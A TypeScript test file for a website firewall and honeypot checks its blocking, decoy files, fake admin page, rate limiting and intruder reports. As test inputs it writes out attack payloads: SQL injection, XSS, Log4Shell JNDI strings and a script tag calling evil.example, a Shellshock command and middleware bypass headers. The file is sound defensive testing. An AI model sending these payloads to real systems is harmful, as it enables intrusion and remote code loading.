import assert from "node:assert/strict";
import { test } from "node:test";
import { page, PHONE, quietly, SMALL, wall, type Site } from "./testing.ts";

const THIEF = "203.0.113.9";
const browser = { accept: "text/html" };
/** Three attacks, which is enough for a block. */
const misbehave = async ({ visit }: ReturnType<typeof wall>, from = THIEF) => {
  for (let i = 0; i < 3; i++) await visit("/?id=1'+or+1=1", { from });
};
const never = () => Promise.reject(new Error("The memory was asked"));

test("an ordinary visit goes straight to the site and waits for nothing", async () => {
  const { visit, reached } = wall({ patience: 50, store: { enter: never, step: never, note: never, site: () => new Promise(() => {}) } });
  const response = await quietly(() => visit("/?utm_source=mail&q=it's+here"));
  assert.equal(await response.text(), "home");
  assert.deepEqual(reached, ["GET /?utm_source=mail&q=it%27s+here"]);
});

test("pages get the missing safety headers", async () => {
  const { visit } = wall();
  assert.equal((await visit("/")).headers.get("strict-transport-security"), "max-age=31536000");
});

test("the first visit puts the site on the list and checks it, and the next ones don't", async () => {
  const { visit, reached, report } = wall();
  await visit("/");
  assert.ok(reached.includes("GET /.env"));
  assert.deepEqual(report().sites.map((s) => [s.host, s.checks.length]), [["shop.example", 3]]);
  reached.length = 0;
  await visit("/");
  assert.deepEqual(reached, ["GET /"]);
});

test("the site is checked again after six hours", async () => {
  const { visit, settle, reached, clock } = wall();
  await settle();
  clock.now += 6 * 3_600_000 + 1;
  await visit("/");
  assert.ok(reached.includes("GET /.git/config"));
});

test("a form reaches the site exactly as it was sent", async () => {
  const { post, settle } = wall();
  await settle();
  const response = await post("/contact", { name: "Zoë O'Brien", note: "100% & more" });
  assert.equal(await response.text(), `Thanks for: ${new URLSearchParams({ name: "Zoë O'Brien", note: "100% & more" })}`);
});

test("an attack in the address never reaches the site", async () => {
  const { visit, settle, reached, report } = wall();
  await settle();
  const response = await visit("/item?id=1'+or+1=1", { from: THIEF });
  assert.equal(response.status, 403);
  assert.deepEqual(reached, []);
  assert.equal(report().intruders[0].trail[0].note, "Tried a database attack on /item");
});

test("an attack in a form never reaches the site", async () => {
  const { post, settle, reached, report } = wall();
  await settle();
  assert.equal((await post("/contact", { name: "admin'--" }, { from: THIEF })).status, 403);
  assert.deepEqual(reached, []);
  assert.equal(report().intruders[0].trail[0].signal, "attack");
});

test("a known hacking tool is turned away", async () => {
  const { visit, settle, reached, report } = wall();
  await settle();
  assert.equal((await visit("/", { from: THIEF, headers: { "user-agent": "sqlmap/1.8" } })).status, 403);
  assert.deepEqual(reached, []);
  assert.equal(report().intruders[0].kind, "Hacking tool");
});

test("after three attacks they can look, but not send", async () => {
  const it = wall();
  await it.settle();
  await misbehave(it);
  it.reached.length = 0;
  assert.equal((await it.post("/contact", undefined, { from: THIEF })).status, 403);
  assert.deepEqual(it.reached, []);
  assert.equal((await it.visit("/", { from: THIEF })).status, 200);
  assert.equal((await it.post("/contact")).status, 200, "everyone else is unaffected");
});

test("a blocked visitor can't open a live connection either", async () => {
  const it = wall();
  await it.settle();
  await misbehave(it);
  assert.equal((await it.visit("/live", { from: THIEF, headers: { upgrade: "websocket" } })).status, 403);
});

test("a refusal is a readable page for people and data for programs, and says nothing about a shield", async () => {
  const it = wall();
  const human = await it.visit("/?q=<script>alert(1)</script>", { headers: browser });
  assert.match(human.headers.get("content-type")!, /text\/html/);
  const text = await human.text();
  assert.match(text, /This request was blocked/);
  assert.doesNotMatch(text + JSON.stringify([...human.headers]), /shield|decoy|trap/i);
  const program = await it.visit("/?q=<script>alert(1)</script>", { headers: { accept: "application/json" } });
  assert.equal(((await program.json()) as { error: string }).error, "blocked");
});

test("the fake secrets file is handed out even if the site has a real one", async () => {
  const site: Site = (url, r) => (url.pathname === "/.env" ? new Response("REAL_PASSWORD=hunter2") : SMALL(url, r));
  const { visit, settle, reached } = wall({ site });
  await settle();
  for (const path of ["/.env", "/%2eenv", "/.ENV"]) {
    const text = await (await visit(path, { from: THIEF })).text();
    assert.doesNotMatch(text, /hunter2/);
    assert.match(text, /INTERNAL_API_KEY=ik_prod_/);
  }
  assert.deepEqual(reached, []);
});

test("other private files are never handed out: the visitor gets the site's own 'not found' page", async () => {
  const site: Site = (url, r) => (url.pathname.includes(".git") || url.pathname === "/backup.sql" ? new Response("[core] REAL") : SMALL(url, r));
  const { visit, settle, report } = wall({ site });
  await settle();
  for (const path of ["/.git/config", "/.git%2fconfig", "/backup.sql"]) {
    const response = await visit(path, { from: THIEF });
    assert.equal(response.status, 404, path);
    assert.equal(await response.text(), "Nothing here", path);
  }
  assert.equal(report().intruders[0].trail[0].note, "Looked for /.git/config");
});

test("a private file the site leaves open is reported to the owner", async () => {
  const site: Site = (url, r) => (url.pathname === "/.env" ? new Response("REAL_PASSWORD=hunter2") : SMALL(url, r));
  const { visit, report } = wall({ site });
  await visit("/");
  assert.match(report().sites[0].checks.find((c) => c.problem)!.problem!, /\/\.env/);
});

test("where the site has no admin area, the fake one is there", async () => {
  const { visit, settle } = wall();
  await settle();
  const text = await (await visit("/admin", { from: THIEF })).text();
  assert.match(text, /Staff sign in/);
  assert.match(text, /shop\.example admin/);
});

test("a site's own admin area is never covered, and signing in there works", async () => {
  const site: Site = async (url, r) => {
    if (url.pathname === "/admin") return r.method === "POST" ? page(`Welcome ${await r.text()}`) : page("The real admin area");
    return url.pathname === "/admin/orders" ? page("Real orders") : SMALL(url, r);
  };
  const { visit, post, settle, report } = wall({ site });
  await settle();
  assert.equal(await (await visit("/admin")).text(), "The real admin area");
  assert.equal(await (await visit("/admin/orders")).text(), "Real orders");
  assert.equal(await (await post("/admin", { user: "me" })).text(), "Welcome user=me");
  assert.equal((await visit("/admin/nothing")).status, 404);
  assert.match(await (await visit("/internal/admin", { from: THIEF })).text(), /Staff sign in/);
  assert.deepEqual(report().intruders.map((i) => i.ip), [THIEF]);
});

test("a live feed the site really has at a decoy address isn't held up", async () => {
  const feed = () => {
    const start = (stream: ReadableStreamDefaultController) => stream.enqueue(new TextEncoder().encode("data: hello\n\n"));
    return new Response(new ReadableStream({ start }), { headers: { "content-type": "text/event-stream" } });
  };
  const missing: [string, Site][] = [["says 'not found'", SMALL], ["answers every address", () => page("App")]];
  for (const [how, rest] of missing) {
    const { visit, settle } = wall({ site: (url, r) => (url.pathname === "/api/internal/live" ? feed() : rest(url, r)) });
    await settle();
    const response = await Promise.race([visit("/api/internal/live"), new Promise<null>((done) => setTimeout(done, 1000, null))]);
    assert.ok(response, `A site that ${how}: the feed never arrived`);
    const { value } = await response.body!.getReader().read();
    assert.equal(new TextDecoder().decode(value), "data: hello\n\n", how);
  }
});

test("a big upload to an address the site really has isn't kept in memory", async (t) => {
  const size = 4_000_000;
  let received = 0;
  const site: Site = async (url, r) => {
    if (url.pathname !== "/api/internal/upload") return SMALL(url, r);
    for await (const chunk of r.body as unknown as AsyncIterable<Uint8Array>) received += chunk.byteLength;
    return page("Saved");
  };
  const { visit, settle } = wall({ site });
  await settle();
  const copies = t.mock.method(Request.prototype, "clone");
  let sent = 0;
  const pull = (stream: ReadableStreamDefaultController) => {
    if (sent >= size) return stream.close();
    sent += 100_000;
    stream.enqueue(new Uint8Array(100_000));
  };
  const headers = { "content-type": "image/png", "content-length": String(size) };
  const response = await visit("/api/internal/upload", { method: "POST", body: new ReadableStream({ pull }), headers, duplex: "half" } as RequestInit);
  assert.equal(await response.text(), "Saved");
  assert.equal(received, size);
  assert.equal(copies.mock.callCount(), 0, "a second copy was kept");
});

test("a page added under a decoy address wins at once", async () => {
  let built = false;
  const site: Site = (url, r) => (built && url.pathname === "/admin" ? page("Brand new") : SMALL(url, r));
  const { visit, settle } = wall({ site });
  await settle();
  assert.match(await (await visit("/admin")).text(), /Staff sign in/);
  built = true;
  assert.equal(await (await visit("/admin")).text(), "Brand new");
});

test("in an app that answers every address, the fake admin area is at the spare one", async () => {
  const { visit, settle } = wall({ site: () => page("<title>App</title>") });
  await settle();
  assert.equal(await (await visit("/admin")).text(), "<title>App</title>");
  assert.match(await (await visit("/internal/admin", { from: THIEF })).text(), /Staff sign in/);
  assert.match(await (await visit("/.env", { from: THIEF })).text(), /ADMIN_URL=https:\/\/shop\.example\/internal\/admin\n/);
});

test("the whole story: blocked, finds a way in, steals fake customers, and it's all written down", async () => {
  const { visit, post, settle, report, reached } = wall();
  await settle();
  const as = { from: THIEF };
  assert.equal((await visit("/?id=1'+union+select+1,2", as)).status, 403);
  const env = await (await visit("/.env", as)).text();
  const key = env.match(/INTERNAL_API_KEY=(\S+)/)![1];
  const stolen = (await (await visit("/api/internal/customers?limit=100", { ...as, headers: { "x-api-key": key } })).json()) as {
    customers: { email: string }[];
  };
  assert.equal(stolen.customers.length, 100);
  assert.ok(stolen.customers.every((c) => c.email.endsWith("@example.com")));

  const opened = await post("/admin", { username: "admin", password: env.match(/ADMIN_PASSWORD=(\S+)/)![1] }, as);
  const cookie = opened.headers.get("set-cookie")!.split(";")[0];
  assert.match(await (await visit(opened.headers.get("location")!, { ...as, headers: { cookie } })).text(), /Download CSV/);

  reached.length = 0;
  assert.equal((await post("/contact", undefined, as)).status, 403);
  assert.deepEqual(reached, [], "locked out of the real site");
  const [intruder] = report().intruders;
  assert.equal(intruder.depth, 4);
  assert.equal(intruder.loot, 125);
  assert.deepEqual(intruder.trail.map((t) => t.signal), ["attack", "bait_taken", "bait_used", "bait_used", "bait_used"]);
});

test("a blocked visitor can't use a decoy address to send something to the real site", async () => {
  const site: Site = (url, r) => (url.pathname === "/admin/save" && r.method === "POST" ? page("Saved") : SMALL(url, r));
  const it = wall({ site });
  await it.settle();
  assert.equal(await (await it.post("/admin/save")).text(), "Saved");
  await misbehave(it);
  it.reached.length = 0;
  await it.post("/admin/save", { a: "1" }, { from: THIEF });
  await it.post("/admin/save", { a: "' or 1=1" }, { from: "192.0.2.1" });
  assert.deepEqual(it.reached, []);
});

test("a real WordPress site keeps its own addresses", async () => {
  const site: Site = (url, r) => (url.pathname.startsWith("/wp-") || url.pathname === "/index.php" ? page("WordPress") : SMALL(url, r));
  const { visit, post, settle, report } = wall({ site });
  await settle();
  for (const path of ["/wp-login.php", "/wp-admin/", "/wp-content/x.js", "/index.php"]) assert.equal(await (await visit(path)).text(), "WordPress", path);
  assert.equal(await (await post("/wp-admin/admin-ajax.php")).text(), "WordPress");
  assert.equal(report().intruders.length, 0);
});

test("a scanner looking for weak spots gets the site's own answer, and is noted", async () => {
  const { visit, settle, report } = wall();
  await settle();
  const response = await visit("/wp-login.php", { from: THIEF });
  assert.equal(await response.text(), "Nothing here");
  assert.equal(report().intruders[0].trail[0].note, "Looked for /wp-login.php");
});

test("someone following one old link is not treated as an intruder", async () => {
  const { visit, settle, report } = wall();
  await settle();
  assert.equal((await visit("/about.php")).status, 404);
  assert.equal(report().intruders.length, 0);
});

const LOGIN: Record<string, Site> = {
  "says no with an error code": (url, r) => (url.pathname === "/session" && r.method === "POST" ? Response.json({}, { status: 401 }) : SMALL(url, r)),
  "shows the form again": (url, r) => (url.pathname === "/session" ? page("Wrong password", r.method === "POST" ? 200 : 200) : SMALL(url, r)),
};
test("password guessing is stopped after thirty wrong tries, whatever the site answers", async () => {
  for (const [how, path] of [["says no with an error code", "/session"], ["shows the form again", "/account/login"]] as const) {
    const site: Site = (url, r) => LOGIN[how](new URL(url.href.replace("/account/login", "/session")), r);
    const { post, settle, clock } = wall({ site });
    await settle();
    for (let i = 0; i < 30; i++) assert.notEqual((await post(path)).status, 429, how);
    const closed = await post(path, undefined, { headers: browser });
    assert.equal(closed.status, 429, how);
    assert.match(await closed.text(), /Too many tries/);
    assert.equal((await post(path, undefined, { from: "192.0.2.1" })).status === 429, false, "others can still sign in");
    clock.now += 3_600_001;
    assert.notEqual((await post(path)).status, 429, how);
  }
});

test("password guessing on a real WordPress site is stopped too", async () => {
  const site: Site = (url, r) => (url.pathname === "/wp-login.php" ? page("<form>Wrong password</form>") : SMALL(url, r));
  const { post, settle } = wall({ site });
  await settle();
  const statuses = [];
  for (let i = 0; i < 31; i++) statuses.push((await post("/wp-login.php", { pwd: `guess${i}` })).status);
  assert.deepEqual(statuses.slice(29), [200, 429]);
});

test("signing in properly, or using a busy page, never counts as guessing", async () => {
  const site: Site = (url, r) => {
    if (r.method !== "POST") return SMALL(url, r);
    return url.pathname === "/login" ? page("", 302, { location: "/" }) : Response.json({ ok: true });
  };
  const { post, settle } = wall({ site });
  await settle();
  for (let i = 0; i < 60; i++) {
    assert.equal((await post("/login")).status, 302);
    assert.equal((await post("/api/chat")).status, 200);
  }
});

test("ordinary visits and forms cost no storage, which is limited on the free plan", async () => {
  const { visit, post, settle, sql } = wall();
  await settle();
  const changes = () => Number(sql("select total_changes() as n")[0].n);
  const before = changes();
  for (let i = 0; i < 50; i++) {
    await visit("/", { from: `192.0.2.${i}` });
    await visit("/no-such-page", { from: `192.0.2.${i}` });
    await post("/contact", undefined, { from: `192.0.2.${i}` });
  }
  assert.equal(changes(), before);
});

test("a locked site can be read, but nothing can be sent to it", async () => {
  const { visit, post, settle, keeper, reached } = wall();
  await settle();
  const token = (await keeper.signIn({ ip: "1", agent: "", country: "", network: "" }, true, "https://x"))!;
  await keeper.owner(token, "1", { do: "lock", host: "shop.example" });
  assert.equal((await visit("/")).status, 200);
  reached.length = 0;
  const response = await post("/contact", undefined, { headers: browser });
  assert.equal(response.status, 503);
  assert.match(await response.text(), /open for reading only/);
  assert.deepEqual(reached, []);
});

test("a dot after the site's name doesn't get around a lock, or add a second site", async () => {
  const it = wall();
  await it.settle();
  const token = (await it.keeper.signIn({ ip: "1", agent: "", country: "", network: "" }, true, "https://x"))!;
  await it.keeper.owner(token, "1", { do: "lock", host: "shop.example" });
  assert.equal((await it.post("https://shop.example./contact")).status, 503);
  assert.deepEqual(it.report().sites.map((site) => site.host), ["shop.example"]);
});

test("an address the owner wants left alone is passed on whatever it holds", async () => {
  const site: Site = async (url, r) => (url.pathname.startsWith("/hooks/") ? new Response(await r.text()) : SMALL(url, r));
  const it = wall({ site });
  await it.settle();
  const token = (await it.keeper.signIn({ ip: "1", agent: "", country: "", network: "" }, true, "https://x"))!;
  await it.keeper.owner(token, "1", { do: "leave_alone", host: "shop.example", list: "/hooks/*" });
  await misbehave(it);
  const response = await it.post("/hooks/pay.php?x=1'+or+1=1", { a: "admin'--" }, { from: THIEF, headers: { "user-agent": "sqlmap" } });
  assert.equal(await response.text(), "a=admin%27--");
});

test("visitors on http are sent to https, once it's known to work", async () => {
  const { visit, post } = wall();
  const before = await visit("http://shop.example/contact?a=1");
  assert.equal(before.status, 200);
  assert.equal(before.headers.has("strict-transport-security"), false);
  await visit("/");
  const after = await visit("http://shop.example/contact?a=1");
  assert.equal(after.status, 301);
  assert.equal(after.headers.get("location"), "https://shop.example/contact?a=1");
  assert.equal((await post("http://shop.example/contact")).status, 200, "a form isn't lost on the way");
});

test("addresses that other services rely on are never touched", async () => {
  const { visit, reached } = wall({ site: () => page("theirs"), store: { enter: never, site: never } });
  for (const path of ["/.well-known/acme-challenge/LoqXcYV8q5ONbJQxbmR7SCTNo3tiAXDfowyjxAjEuX0", "/cdn-cgi/trace"]) {
    const response = await visit(path);
    assert.equal(await response.text(), "theirs");
    assert.equal(response.headers.has("strict-transport-security"), false);
  }
  assert.equal(reached.length, 2);
});

test("an attack can't hide in robots.txt, or among the addresses that other services rely on", async () => {
  const { visit, settle, reached } = wall();
  await settle();
  for (const path of ["/robots.txt?x=1'+or+1=1", "/.well-known/x?id=1'+or+1=1", "/.well-known/..%2f..%2fsecret"]) {
    assert.equal((await visit(path, { from: THIEF })).status, 403, path);
  }
  assert.match(await (await visit("/.well-known/..%2f.env", { from: THIEF })).text(), /ik_prod_/);
  assert.deepEqual(reached, []);
});

test("an attack in a header, aimed at the site's log or its owner, never reaches the site", async () => {
  const { visit, settle, reached, report } = wall();
  await settle();
  const headers: Record<string, string>[] = [
    { "user-agent": "${jndi:ldap://evil.example/a}" },
    { "x-api-version": "${${::-j}ndi:rmi://evil.example/a}" },
    { referer: `https://a.example/"><script src=//evil.example/x.js></script>` },
    { "user-agent": "() { :;}; /bin/bash -c id" },
  ];
  for (const each of headers) assert.equal((await visit("/", { from: THIEF, headers: each })).status, 403, JSON.stringify(each));
  assert.deepEqual(reached, []);
  assert.equal(report().intruders[0].trail[0].note, "Tried a command attack on /");
});

test("headers that only servers use among themselves can't be used to get past a sign-in", async () => {
  const { visit, settle, reached, report } = wall();
  await settle();
  const headers: Record<string, string>[] = [{ "x-middleware-subrequest": "middleware:middleware" }, { "x-original-url": "/members" }, { "x-rewrite-url": "/members" }];
  for (const each of headers) assert.equal((await visit("/", { from: THIEF, headers: each })).status, 403, JSON.stringify(each));
  assert.deepEqual(reached, []);
  assert.equal(report().intruders[0].trail[0].note, "Tried a sign-in bypass on /");
  // Next.js sets the first one itself when a site's own code asks for something.
  assert.equal((await visit("/", { headers: { "x-middleware-subrequest": "middleware", "user-agent": "Next.js Middleware" } })).status, 200);
});

test("no ordinary browser or program is turned away for what it says about itself", async () => {
  const { visit, settle } = wall();
  await settle();
  const headers: Record<string, string>[] = [
    { "user-agent": "Mozilla/5.0 (Linux; U; Android 9; id; CPH1923 Build/PPR1) AppleWebKit/537.36 (KHTML, like Gecko) UCBrowser/13.4 Mobile Safari/537.36" },
    { "sec-ch-ua": `"Not)A;Brand";v="8", "Chromium";v="138"`, "accept": "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8" },
    { "next-router-state-tree": "%5B%22%22%2C%7B%22children%22%3A%5B%22or%22%2C%7B%7D%5D%7D%2Cnull%2Cnull%2Ctrue%5D", "if-none-match": `W/"a", "b"` },
    { cookie: `prefs={"a":"' or 1=1"}; note=<script>x</script>`, referer: "https://shop.example/?q=it's" },
    { "user-agent": "" },
  ];
  for (const each of headers) assert.equal((await visit("/", { headers: each })).status, 200, JSON.stringify(each));
});

// What browsers add when a page, and not the visitor, asked for something.
const FORCED = {
  "a picture on another site": { "sec-fetch-site": "cross-site", "sec-fetch-mode": "no-cors", "sec-fetch-dest": "image" },
  "a script on another site": { "sec-fetch-site": "cross-site", "sec-fetch-mode": "no-cors", "sec-fetch-dest": "empty" },
  "a picture in a comment on the site itself": { "sec-fetch-site": "same-origin", "sec-fetch-mode": "no-cors", "sec-fetch-dest": "image" },
};
for (const [how, headers] of Object.entries(FORCED)) {
  test(`${how} can't get a visitor blocked`, async () => {
    const { visit, post, settle, report } = wall();
    await settle();
    for (const path of ["/.env", "/.env", "/.git/config", "/admin", "/api/internal/customers", "/wp-login.php", "/shell.php"]) {
      assert.equal(await (await visit(path, { headers })).text(), "Nothing here", path);
    }
    for (let i = 0; i < 3; i++) assert.equal((await visit("/?q=<script>alert(1)</script>", { headers })).status, 403);
    assert.deepEqual(report().intruders, []);
    assert.equal((await post("/contact")).status, 200);
  });
}

test("a page on another site can't sign a visitor in to the trap, or lure them into an attack", async () => {
  const { visit, post, settle, report } = wall();
  await settle();
  const headers = { "sec-fetch-site": "cross-site", "sec-fetch-mode": "navigate", "sec-fetch-dest": "document" };
  assert.equal((await post("/admin", { username: "admin", password: "password" }, { headers })).status, 404);
  assert.equal((await visit("/?q=<script>alert(1)</script>", { headers })).status, 403);
  assert.deepEqual(report().intruders, []);
});

test("someone who follows a link to a decoy, such as the one on the owner's page, does see the trap", async () => {
  const { visit, settle, report } = wall();
  await settle();
  const headers = { "sec-fetch-site": "cross-site", "sec-fetch-mode": "navigate", "sec-fetch-dest": "document", "sec-fetch-user": "?1" };
  assert.match(await (await visit("/.env", { headers })).text(), /ik_prod_/);
  assert.equal(report().intruders.length, 1);
});

test("a private file that isn't there gets the same answer as without a shield", async () => {
  const site: Site = (url) => (url.pathname === "/" ? page("home") : page(`Cannot GET ${url.pathname}`, 404));
  const { visit, settle, report } = wall({ site });
  await settle();
  assert.equal(await (await visit("/.git/config", { from: THIEF })).text(), "Cannot GET /.git/config");
  assert.equal(report().intruders[0].trail[0].note, "Looked for /.git/config");
});

test("a site can offer a download called data.zip", async () => {
  const site: Site = (url, r) => (url.pathname === "/data.zip" ? new Response("PK") : SMALL(url, r));
  const { visit, settle } = wall({ site });
  await settle();
  assert.equal(await (await visit("/data.zip")).text(), "PK");
});

test("robots.txt lists the decoys", async () => {
  const { visit, settle } = wall();
  await settle();
  assert.match(await (await visit("/robots.txt")).text(), /Disallow: \/admin\nDisallow: \/api\/internal\//);
});

test("a flood of suspicious requests is turned away, while pages stay open", async () => {
  const limit = async () => ({ success: false });
  const { visit, post } = wall({ env: { SHIELD_LIMIT: { limit } } });
  assert.equal((await visit("/")).status, 200);
  assert.equal((await post("/contact")).status, 429);
  assert.equal((await visit("/.env")).status, 429);
});

test("a busy service the owner lets through is never too fast", async () => {
  let success = true;
  const it = wall({ env: { SHIELD_LIMIT: { limit: async () => ({ success }) } }, site: () => page("ok") });
  await it.settle();
  const token = (await it.keeper.signIn({ ip: "1", agent: "", country: "", network: "" }, true, "https://x"))!;
  await it.keeper.owner(token, "1", { do: "leave_alone", host: "shop.example", list: "/hooks/*" });
  assert.equal((await it.post("/hooks/pay")).status, 200);
  success = false;
  assert.equal((await it.post("/hooks/pay")).status, 200);
  assert.equal((await it.post("/contact")).status, 429);
});

for (const [state, broken] of [["gives an error", never], ["never answers", () => new Promise<never>(() => {})]] as const) {
  test(`if the shield's memory ${state}, the site keeps working and the decoys stay hidden`, async () => {
    const store = { enter: broken, step: broken, note: broken, site: broken, refused: broken, learn: broken, saveChecks: broken };
    const { visit, post } = wall({ store, patience: 50 });
    await quietly(async () => {
      assert.equal((await visit("/")).status, 200);
      assert.equal((await post("/contact")).status, 200);
      assert.equal((await visit("/.env")).status, 404);
      assert.equal((await visit("/admin")).status, 404);
      assert.equal((await visit("/?id=1'+or+1=1")).status, 403, "a plain attack is still refused");
    });
  });
}

test("if the shield itself fails, the request goes to the site, and never twice", async () => {
  const limit = () => {
    throw new Error("A mistake in the shield");
  };
  const { post, reached } = wall({ env: { SHIELD_LIMIT: { limit } } });
  assert.equal((await quietly(() => post("/contact"))).status, 200);
  assert.deepEqual(reached, ["POST /contact"]);
});

test("a site that can't be reached gives a clear answer", async () => {
  const site: Site = () => {
    throw new Error("connection lost");
  };
  const { visit, post, reached } = wall({ site });
  await quietly(async () => {
    assert.equal((await visit("/")).status, 502);
    reached.length = 0;
    assert.equal((await post("/contact")).status, 502);
  });
  assert.equal(reached.filter((r) => r.startsWith("POST")).length, 1);
});

test("the visitor's own details reach the site unchanged", async () => {
  let seen: Headers | undefined;
  const { visit } = wall({ site: (url, r) => ((seen ??= r.headers), SMALL(url, r)) });
  await visit("/", { headers: { cookie: "a=1", "x-custom": "yes" } });
  assert.deepEqual([seen!.get("cookie"), seen!.get("x-custom"), seen!.get("user-agent")], ["a=1", "yes", PHONE]);
});
